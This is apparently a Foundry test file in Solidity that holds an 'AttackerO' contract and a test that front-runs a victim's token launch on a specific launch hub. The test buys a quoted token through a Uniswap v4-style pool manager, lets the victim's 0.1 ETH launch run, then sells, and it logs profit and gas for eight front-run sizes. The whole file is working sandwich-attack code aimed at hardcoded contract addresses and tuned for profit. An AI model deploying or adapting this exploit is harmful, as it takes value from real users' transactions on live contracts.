// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

interface VmO {
    function deal(address,uint256) external;
    function snapshot() external returns (uint256);
    function revertTo(uint256) external returns (bool);
}
interface IERC20O { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns (bool); }
interface IHUBO {
    struct LaunchParams {
        string name; string symbol; uint256 totalSupply; uint256 launchDelay; uint256 maxWallet; uint256 limitWindow;
        bytes32 salt; string description; string website; string telegram; string twitter; string logoURI; string tokenURI;
        uint256 targetFdvWeth; uint256 devBuyMinTokens; uint64 vestingCliff; uint64 vestingDuration;
        uint256 seedEth; uint256 buyEth; address quoteToken; uint24 wethQuoteFee;
    }
    function launch(uint8 slotId, LaunchParams calldata p) external payable returns (address token, uint256 positionId);
}
interface IPMO {
    struct SwapParams { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }
    struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256);
    function take(address currency, address to, uint256 amount) external;
    function settle() external payable returns (uint256);
    function sync(address currency) external;
}
contract AttackerO {
    IPMO constant PM = IPMO(0x8366a39CC670B4001A1121B8F6A443A643e40951);
    address constant NVDA = 0xd0601CE157Db5bdC3162BbaC2a2C8aF5320D9EEC;
    address constant NATIVE = address(0);
    receive() external payable {}
    function buy() external payable { PM.unlock(abi.encode(uint8(0), msg.value)); }
    function sell(uint256 amt) external { PM.unlock(abi.encode(uint8(1), amt)); }
    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "pm");
        (uint8 act, uint256 amt) = abi.decode(data, (uint8, uint256));
        IPMO.PoolKey memory key = IPMO.PoolKey({currency0: NATIVE, currency1: NVDA, fee: 10000, tickSpacing: 200, hooks: address(0)});
        if (act == 0) {
            int256 d = PM.swap(key, IPMO.SwapParams({zeroForOne: true, amountSpecified: -int256(amt), sqrtPriceLimitX96: 4295128740}), "");
            int128 d0 = int128(d >> 128); int128 d1 = int128(d);
            PM.settle{value: uint256(uint128(-d0))}();
            if (d1 > 0) PM.take(NVDA, address(this), uint256(uint128(d1)));
        } else {
            int256 d = PM.swap(key, IPMO.SwapParams({zeroForOne: false, amountSpecified: -int256(amt), sqrtPriceLimitX96: 1461446703485210103287273052203988822378723970341}), "");
            int128 d0 = int128(d >> 128); int128 d1 = int128(d);
            if (d0 > 0) PM.take(NATIVE, address(this), uint256(uint128(d0)));
            if (d1 < 0) { PM.sync(NVDA); IERC20O(NVDA).transfer(address(PM), uint256(uint128(-d1))); PM.settle(); }
        }
        return "";
    }
}
contract OptimizeTest {
    VmO constant vm = VmO(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    address constant HUB = 0x229Faa919ABf14279E2461Dba53F039c5B4C7E29;
    address constant NVDA = 0xd0601CE157Db5bdC3162BbaC2a2C8aF5320D9EEC;
    uint256 constant VICTIM = 0.1 ether;
    function _params() internal pure returns (IHUBO.LaunchParams memory p) {
        p = IHUBO.LaunchParams({
            name: "Opt Test", symbol: "OPT", totalSupply: 1e27, launchDelay: 0, maxWallet: 2e25, limitWindow: 10,
            salt: bytes32(uint256(0x22222)), description: "", website: "", telegram: "", twitter: "", logoURI: "", tokenURI: "",
            targetFdvWeth: 1.5e18, devBuyMinTokens: 0, vestingCliff: 0, vestingDuration: 0, seedEth: 0,
            buyEth: VICTIM, quoteToken: NVDA, wethQuoteFee: 10000
        });
    }
    function test_optimize_front_0p1_victim() public {
        vm.deal(address(this), 10 ether);
        uint256[8] memory sizes = [uint256(0.3 ether),0.4 ether,0.5 ether,0.75 ether,1.0 ether,1.5 ether,2.0 ether,3.0 ether];
        for (uint i=0;i<sizes.length;i++) {
            uint256 snap = vm.snapshot();
            AttackerO a = new AttackerO();
            uint256 g0 = gasleft();
            a.buy{value: sizes[i]}();
            uint256 gBuy = g0 - gasleft();
            uint256 nv = IERC20O(NVDA).balanceOf(address(a));
            (address tok,) = IHUBO(HUB).launch{value: VICTIM}(3, _params());
            tok;
            uint256 g1 = gasleft();
            a.sell(nv);
            uint256 gSell = g1 - gasleft();
            uint256 fin = address(a).balance;
            emit log_named_uint("front_wei", sizes[i]);
            emit log_named_uint("profit_wei", fin > sizes[i] ? fin - sizes[i] : 0);
            emit log_named_uint("gas_buy", gBuy);
            emit log_named_uint("gas_sell", gSell);
            require(vm.revertTo(snap), "revert");
        }
    }
}
